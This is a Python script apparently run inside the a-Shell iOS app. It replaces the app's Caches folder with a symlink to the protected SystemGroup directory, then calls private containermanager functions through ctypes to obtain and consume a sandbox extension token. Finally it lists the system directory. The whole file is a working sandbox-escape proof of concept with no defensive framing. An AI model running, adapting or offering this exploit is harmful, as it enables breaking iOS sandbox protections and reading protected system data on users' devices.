#!/usr/bin/env python3
# wqfiles_port.py v11 — test query configs + new container_query_result_* API
import os, sys, ctypes, shutil

def p(*a): print(*a, flush=True)

GROUP_ID = "group.AsheKube.a-Shell"
GROUP_CONTAINER = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{GROUP_CONTAINER}/Library/Caches"
TARGET = "/private/var/containers/Shared/SystemGroup"

def main():
    p("=== v11 ===")

    p(f"[1] swap {CACHES} -> {TARGET}")
    try:
        if os.path.islink(CACHES): os.unlink(CACHES)
        elif os.path.isdir(CACHES): shutil.rmtree(CACHES)
        elif os.path.exists(CACHES): os.unlink(CACHES)
        os.makedirs(os.path.dirname(CACHES), exist_ok=True)
        os.symlink(TARGET, CACHES)
        p("  swap OK")
    except Exception as e:
        p(f"  swap err: {e}"); sys.exit(1)

    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    cf = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")

    p("\n[2] Symbol scan:")
    syms = [
        "container_query_create",
        "container_query_set_class",
        "container_query_set_group_identifiers",
        "container_query_operation_set_part",
        "container_query_operation_set_flags",
        "container_query_get_single_result",
        "container_query_free",
        "container_copy_sandbox_token",
        "container_object_get_path",
        "container_copy_path",
        "container_object_copy_path",
        "container_object_get_identifier",
        "container_query_result_get_container",
        "container_query_result_copy_container",
        "container_query_result_copy_sandbox_token",
        "container_query_result_get_sandbox_token",
        "container_query_result_copy_path",
        "container_query_result_get_path",
        "container_query_result_get_identifier",
    ]
    avail = {}
    for s in syms:
        v = hasattr(cm, s)
        avail[s] = v
        if v: p(f"  YES {s}")

    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    if avail.get("container_query_operation_set_part"):
        cm.container_query_operation_set_part.restype = None
        cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    if avail.get("container_query_operation_set_flags"):
        cm.container_query_operation_set_flags.restype = None
        cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    cm.container_copy_sandbox_token.restype = ctypes.c_char_p
    cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    cm.container_object_get_path.restype = ctypes.c_char_p
    cm.container_object_get_path.argtypes = [ctypes.c_void_p]
    cm.container_copy_path.restype = ctypes.c_char_p
    cm.container_copy_path.argtypes = [ctypes.c_void_p]
    if avail.get("container_object_get_identifier"):
        cm.container_object_get_identifier.restype = ctypes.c_char_p
        cm.container_object_get_identifier.argtypes = [ctypes.c_void_p]
    if avail.get("container_query_result_get_container"):
        cm.container_query_result_get_container.restype = ctypes.c_void_p
        cm.container_query_result_get_container.argtypes = [ctypes.c_void_p]
    if avail.get("container_query_result_copy_sandbox_token"):
        cm.container_query_result_copy_sandbox_token.restype = ctypes.c_char_p
        cm.container_query_result_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    if avail.get("container_query_result_copy_container"):
        cm.container_query_result_copy_container.restype = ctypes.c_void_p
        cm.container_query_result_copy_container.argtypes = [ctypes.c_void_p]
    if avail.get("container_query_result_copy_path"):
        cm.container_query_result_copy_path.restype = ctypes.c_char_p
        cm.container_query_result_copy_path.argtypes = [ctypes.c_void_p]

    xpc.xpc_string_create.restype = ctypes.c_void_p
    xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    kCFStringEncodingUTF8 = 0x08000100
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    cf.CFArrayCreate.restype = ctypes.c_void_p
    cf.CFArrayCreate.argtypes = [ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), ctypes.c_long, ctypes.c_void_p]

    def make_xpc_string(s): return xpc.xpc_string_create(s.encode())
    def make_cfarray(s):
        cfstr = cf.CFStringCreateWithCString(None, s.encode(), kCFStringEncodingUTF8)
        arr = (ctypes.c_void_p * 1)(cfstr)
        return cf.CFArrayCreate(None, arr, 1, None)

    def report(r):
        p(f"  result={r}")
        if not r: return None
        cp = cm.container_copy_path(r)
        p(f"    copy_path: {cp}")
        op = cm.container_object_get_path(r)
        p(f"    object_get_path: {op}")
        if avail.get("container_object_get_identifier"):
            oi = cm.container_object_get_identifier(r)
            p(f"    object_get_identifier: {oi}")
        tok = cm.container_copy_sandbox_token(r)
        p(f"    copy_sandbox_token: {tok[:60] if tok else None}")
        if tok: return tok
        if avail.get("container_query_result_get_container"):
            c = cm.container_query_result_get_container(r)
            p(f"    result_get_container: {c}")
            if c:
                cp2 = cm.container_copy_path(c)
                p(f"      copy_path(c): {cp2}")
                tok2 = cm.container_copy_sandbox_token(c)
                p(f"      copy_sandbox_token(c): {tok2[:60] if tok2 else None}")
                if tok2: return tok2
        if avail.get("container_query_result_copy_sandbox_token"):
            tok3 = cm.container_query_result_copy_sandbox_token(r)
            p(f"    result_copy_sandbox_token: {tok3[:60] if tok3 else None}")
            if tok3: return tok3
        if avail.get("container_query_result_copy_path"):
            cp3 = cm.container_query_result_copy_path(r)
            p(f"    result_copy_path: {cp3}")
        return None

    configs = [
        ("xpc_str, part=3, std_flags",   "xpc",  3,  0x0000008000000000, True),
        ("xpc_str, part=3, alt_flags",   "xpc",  3,  0x0000000800000000, True),
        ("xpc_str, part=3, flags=0",     "xpc",  3,  0, True),
        ("xpc_str, part=3, no_flags",    "xpc",  3,  0, False),
        ("xpc_str, no_part, std_flags",  "xpc",  -1, 0x0000008000000000, True),
        ("xpc_str, no_part, no_flags",   "xpc",  -1, 0, False),
        ("cf_arr, part=3, std_flags",    "cf",   3,  0x0000008000000000, True),
        ("cf_arr, no_part, no_flags",    "cf",   -1, 0, False),
    ]

    token = None
    for label, gtype, part, flags, set_flags in configs:
        p(f"\n[3] {label}")
        q = cm.container_query_create()
        if not q: p("  query NULL"); continue
        gobj = make_xpc_string(GROUP_ID) if gtype == "xpc" else make_cfarray(GROUP_ID)
        cm.container_query_set_class(q, 7)
        cm.container_query_set_group_identifiers(q, gobj)
        if part >= 0: cm.container_query_operation_set_part(q, part)
        if set_flags: cm.container_query_operation_set_flags(q, flags)
        r = cm.container_query_get_single_result(q)
        tok = report(r)
        cm.container_query_free(q)
        if tok:
            token = tok
            p(f"\n[+] TOKEN from {label}")
            break

    if not token:
        p("\n[!] no token")
        sys.exit(2)

    p(f"\n[4] Consume: {token[:60]!r}...")
    handle = sb.sandbox_extension_consume(token)
    p(f"  handle={handle}")
    if handle < 0:
        p("[!] consume failed"); sys.exit(3)

    p(f"\n[5] listdir {TARGET}")
    try:
        items = os.listdir(TARGET)
        p(f"[+] SUCCESS: {len(items)} items")
        for it in items[:10]: p(f"  {it}")
    except Exception as e:
        p(f"[!] err: {e}")

if __name__ == "__main__":
    main()
